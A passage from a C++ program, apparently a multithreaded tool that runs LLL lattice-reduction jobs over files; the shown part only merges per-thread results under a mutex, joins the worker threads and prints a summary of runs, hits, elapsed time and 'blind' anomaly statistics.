                              << " | elapsed=" << (now_sec() - t0) << "s\n" << std::flush;
                }
            }
            if (do_blind && local_min_bits < 999.0) {
                std::lock_guard<std::mutex> lk(io_mtx);
                if (local_min_bits < global_min_blind_bits) {
                    global_min_blind_bits = local_min_bits;
                }
            }
        });
    }
    for (auto& th : pool) th.join();

    std::cout << "SUMMARY files=" << files.size() << " lll_runs=" << lll_runs.load()
              << " hits=" << hits.load() << " elapsed=" << (now_sec() - t0) << "s";
    if (do_blind) {
        std::cout << " blind_anomalies=" << blind_anomalies.load()
                  << " global_min_blind_bits=" << global_min_blind_bits;
    }
    std::cout << "\n";
    return 0;
}

